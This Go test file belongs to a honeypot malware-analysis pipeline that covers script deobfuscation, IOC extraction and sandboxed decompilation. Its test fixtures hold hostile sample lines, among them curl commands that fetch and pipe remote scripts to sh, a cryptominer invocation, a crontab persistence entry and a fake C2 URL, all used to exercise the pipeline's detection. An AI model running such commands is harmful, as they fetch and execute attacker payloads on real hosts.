package pipeline

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestDeobfuscateScriptMultiLayer(t *testing.T) {
	inner := "curl -fsSL http://203.0.113.99/miner.elf -o /tmp/m && crontab -l"
	layer1 := "echo " + base64.StdEncoding.EncodeToString([]byte(inner)) + " | base64 -d"
	layer2 := "echo " + base64.StdEncoding.EncodeToString([]byte(layer1)) + " | base64 -d"

	res := DeobfuscateScript(layer2)
	if res.LayersDecoded != 2 {
		t.Fatalf("LayersDecoded = %d, want 2 (deobfuscated=%q)", res.LayersDecoded, res.Deobfuscated)
	}
	if !strings.Contains(res.Deobfuscated, "http://203.0.113.99/miner.elf") {
		t.Errorf("expected inner URL in deobfuscated output, got %q", res.Deobfuscated)
	}
}

func TestExtractIOCs(t *testing.T) {
	sample := `
	curl -fsSL http://203.0.113.42:8080/stage2.sh | sh
	xmrig -o stratum+tcp://pool.example.invalid:3333 -u 0x1111111111111111111111111111111111111111
	echo "* * * * * /tmp/bot" | crontab -
	ping 127.0.0.1
	`
	iocs := ExtractIOCs(sample)
	if len(iocs.IPs) != 1 || iocs.IPs[0] != "203.0.113.42" {
		t.Errorf("IPs = %v, want [203.0.113.42]", iocs.IPs)
	}
	if len(iocs.URLs) != 1 || iocs.URLs[0] != "http://203.0.113.42:8080/stage2.sh" {
		t.Errorf("URLs = %v", iocs.URLs)
	}
	if len(iocs.Wallets) != 1 || !strings.HasPrefix(iocs.Wallets[0], "0x1111") {
		t.Errorf("Wallets = %v", iocs.Wallets)
	}
	if len(iocs.Persistence) != 1 || iocs.Persistence[0] != "crontab" {
		t.Errorf("Persistence = %v, want [crontab]", iocs.Persistence)
	}
}

func TestDockerSandboxRunnerIsolationAndFallback(t *testing.T) {
	badCfg := DefaultSandboxConfig()
	badCfg.NetworkMode = "bridge"
	if _, err := NewDockerSandboxRunner(badCfg, nil); err == nil {
		t.Fatal("expected error when NetworkMode != none")
	}

	var calls [][]string
	execFn := func(_ context.Context, name string, args ...string) ([]byte, error) {
		calls = append(calls, append([]string{name}, args...))
		if len(calls) == 2 {
			return nil, errors.New("ghidra timeout")
		}
		return []byte("int main() { return 0; }\n"), nil
	}

	runner, err := NewDockerSandboxRunner(DefaultSandboxConfig(), execFn)
	if err != nil {
		t.Fatalf("NewDockerSandboxRunner: %v", err)
	}

	elfMagic := append([]byte{0x7f, 'E', 'L', 'F'}, make([]byte, 60)...)
	analyzer := &StaticAnalyzer{Sandbox: runner}
	res, err := analyzer.Analyze(context.Background(), "fixture.elf", elfMagic)
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}
	if len(calls) != 3 {
		t.Fatalf("expected 3 sandbox calls (yara, ghidra, rizin fallback), got %d", len(calls))
	}
	for i, c := range calls {
		if tool := []string{"yara", "ghidra", "rizin"}[i]; !strings.Contains(strings.Join(c, " "), "crawler/sandbox-"+tool+":") {
			t.Errorf("call %d should invoke %s: %v", i, tool, c)
		}
		joined := strings.Join(c, " ")
		for _, required := range []string{"--network=none", "--pull=never", "--read-only", "--cap-drop=ALL", "--security-opt=no-new-privileges"} {
			if !strings.Contains(joined, required) {
				t.Errorf("call %d missing %s: %s", i, required, joined)
			}
		}
	}
	if res.DecompilerUsed != "rizin" || !res.SandboxIsolated {
		t.Errorf("expected rizin fallback with SandboxIsolated=true, got tool=%q isolated=%v", res.DecompilerUsed, res.SandboxIsolated)
	}
	if !strings.Contains(res.DecompiledCode, "int main()") {
		t.Errorf("unexpected decompiled code: %q", res.DecompiledCode)
	}
}

func TestDockerSandboxRunnerReadsJadxSources(t *testing.T) {
	execFn := func(_ context.Context, _ string, args ...string) ([]byte, error) {
		for i, a := range args {
			if a == "-v" && i+1 < len(args) && strings.HasSuffix(args[i+1], ":/output:rw") {
				outDir := strings.TrimSuffix(args[i+1], ":/output:rw")
				srcDir := filepath.Join(outDir, "src", "com", "example")
				if err := os.MkdirAll(srcDir, 0o700); err != nil {
					return nil, err
				}
				if err := os.WriteFile(filepath.Join(srcDir, "Dropper.java"), []byte("class Dropper { String c2 = \"http://203.0.113.88/c2\"; }\n"), 0o600); err != nil {
					return nil, err
				}
			}
		}
		return []byte("INFO - done\n"), nil
	}
	runner, err := NewDockerSandboxRunner(DefaultSandboxConfig(), execFn)
	if err != nil {
		t.Fatal(err)
	}
	jarBytes := append([]byte{'P', 'K', 0x03, 0x04}, []byte("META-INF/MANIFEST.MF")...)
	analyzer := &StaticAnalyzer{Sandbox: runner}
	res, err := analyzer.Analyze(context.Background(), "sample.jar", jarBytes)
	if err != nil {
		t.Fatalf("Analyze: %v", err)
	}
	if !strings.Contains(res.DecompiledCode, "class Dropper") {
		t.Fatalf("expected decompiled Java source, got %q", res.DecompiledCode)
	}
	if len(res.IOCs.URLs) != 1 || res.IOCs.URLs[0] != "http://203.0.113.88/c2" {
		t.Errorf("expected C2 URL from decompiled Java source, got %v", res.IOCs.URLs)
	}
}

func TestDockerSandboxRunnerKillsContainerOnTimeout(t *testing.T) {
	var rmCalled bool
	var runCount int
	var containerName string
	execFn := func(ctx context.Context, _ string, args ...string) ([]byte, error) {
		if len(args) >= 3 && args[0] == "rm" && args[1] == "-f" {
			rmCalled = true
			if args[2] != containerName {
				t.Errorf("rm -f targeted %q, want %q", args[2], containerName)
			}
			return nil, nil
		}
		runCount++
		for i, a := range args {
			if a == "--name" && i+1 < len(args) {
				containerName = args[i+1]
			}
		}
		<-ctx.Done()
		return nil, ctx.Err()
	}

	cfg := DefaultSandboxConfig()
	cfg.Timeout = 10 * time.Millisecond
	runner, err := NewDockerSandboxRunner(cfg, execFn)
	if err != nil {
		t.Fatal(err)
	}
	elfMagic := append([]byte{0x7f, 'E', 'L', 'F'}, make([]byte, 60)...)
	if _, err := runner.Decompile(context.Background(), FormatELF, "hang.elf", elfMagic); err == nil {
		t.Fatal("expected timeout error")
	}
	if !rmCalled {
		t.Fatal("expected docker rm -f cleanup on sandbox timeout")
	}
	if runCount != 1 {
		t.Fatalf("expected fallback to be skipped after timeout, got %d container runs", runCount)
	}
}

func TestSandboxConfigRequiresPinnedImages(t *testing.T) {
	if err := DefaultSandboxConfig().Validate(); err != nil {
		t.Fatalf("default config: %v", err)
	}
	for _, image := range []string{"crawler/x", "crawler/x:latest", "localhost:5000/x"} {
		cfg := DefaultSandboxConfig()
		cfg.YaraImage = image
		if err := cfg.Validate(); err == nil {
			t.Errorf("image %q accepted", image)
		}
	}
	cfg := DefaultSandboxConfig()
	cfg.RizinImage = "crawler/x@sha256:" + strings.Repeat("a", 64)
	if err := cfg.Validate(); err != nil {
		t.Errorf("digest reference rejected: %v", err)
	}
}

func TestStaticAnalyzerMergesYaraMatches(t *testing.T) {
	execFn := func(_ context.Context, _ string, args ...string) ([]byte, error) {
		target := args[len(args)-1]
		return []byte("warning: slow rule\ncryptominer_stratum " + target + "\nimage_only_rule " + target + "\n"), nil
	}
	runner, err := NewDockerSandboxRunner(DefaultSandboxConfig(), execFn)
	if err != nil {
		t.Fatal(err)
	}
	res, err := (&StaticAnalyzer{Sandbox: runner}).Analyze(context.Background(), "m.sh", []byte("xmrig\n"))
	if err != nil {
		t.Fatal(err)
	}
	want := []string{"cryptominer_stratum", "image_only_rule"}
	if !slices.Equal(res.RuleMatches, want) {
		t.Errorf("RuleMatches = %v, want %v", res.RuleMatches, want)
	}
}

func TestFailedYaraScanIsNotCached(t *testing.T) {
	scanFails := true
	execFn := func(_ context.Context, _ string, args ...string) ([]byte, error) {
		if !slices.Contains(args, "yara") {
			return nil, errors.New("decompiler unavailable")
		}
		if scanFails {
			return nil, errors.New("scan broke")
		}
		return []byte("image_only_rule " + args[len(args)-1] + "\n"), nil
	}
	runner, err := NewDockerSandboxRunner(DefaultSandboxConfig(), execFn)
	if err != nil {
		t.Fatal(err)
	}
	orch, err := NewOrchestrator(nil, &StaticAnalyzer{Sandbox: runner}, &MockAIProvider{}, nil)
	if err != nil {
		t.Fatal(err)
	}
	payload := []byte("echo hello\n")
	sha := fmt.Sprintf("%x", sha256.Sum256(payload))
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, sha), payload, 0o600); err != nil {
		t.Fatal(err)
	}
	orch.Artifacts = DirArtifactLoader{Dir: dir}
	process := func(session string) PipelineReport {
		t.Helper()
		report, err := orch.ProcessJob(context.Background(), AnalysisJob{JobID: session, SessionID: session, Events: []CowrieEvent{
			{EventID: "cowrie.command.input", Session: session, Input: "id"},
			{EventID: EventSessionFileDownload, Session: session, SHASum: sha},
		}})
		if err != nil {
			t.Fatal(err)
		}
		return report
	}

	process("first")
	scanFails = false
	second := process("second")
	if second.Deduplicated || len(second.Payloads) != 1 || !slices.Equal(second.Payloads[0].RuleMatches, []string{"image_only_rule"}) {
		t.Fatalf("incomplete analysis was reused: %+v", second)
	}
	if third := process("third"); !third.Deduplicated {
		t.Fatal("complete analysis was not cached")
	}
}

func TestDockerSandboxRunnerUserMatchesDaemonMode(t *testing.T) {
	for _, tc := range []struct{ name, options, want string }{
		{"rootful", "[name=seccomp,profile=builtin name=cgroupns]", "--user=" + sandboxUser()},
		{"rootless", "[name=seccomp,profile=builtin name=rootless name=cgroupns]", "--user=0:0"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			infoCalls := 0
			var runs [][]string
			execFn := func(_ context.Context, _ string, args ...string) ([]byte, error) {
				if args[0] != "info" {
					runs = append(runs, args)
					return nil, nil
				}
				infoCalls++
				if infoCalls == 1 {
					return nil, errors.New("daemon starting")
				}
				return []byte(tc.options), nil
			}
			runner, err := NewDockerSandboxRunner(DefaultSandboxConfig(), execFn)
			if err != nil {
				t.Fatal(err)
			}
			runner.detectRootless = true
			if _, err := runner.ScanYara(context.Background(), "s", nil); err == nil || len(runs) != 0 {
				t.Fatalf("err = %v, runs = %v", err, runs)
			}
			for range 2 {
				if _, err := runner.ScanYara(context.Background(), "s", nil); err != nil {
					t.Fatal(err)
				}
			}
			if infoCalls != 2 || len(runs) != 2 || !slices.Contains(runs[0], tc.want) || !slices.Contains(runs[1], tc.want) {
				t.Errorf("info calls = %d, runs = %v, want %s", infoCalls, runs, tc.want)
			}
		})
	}
}
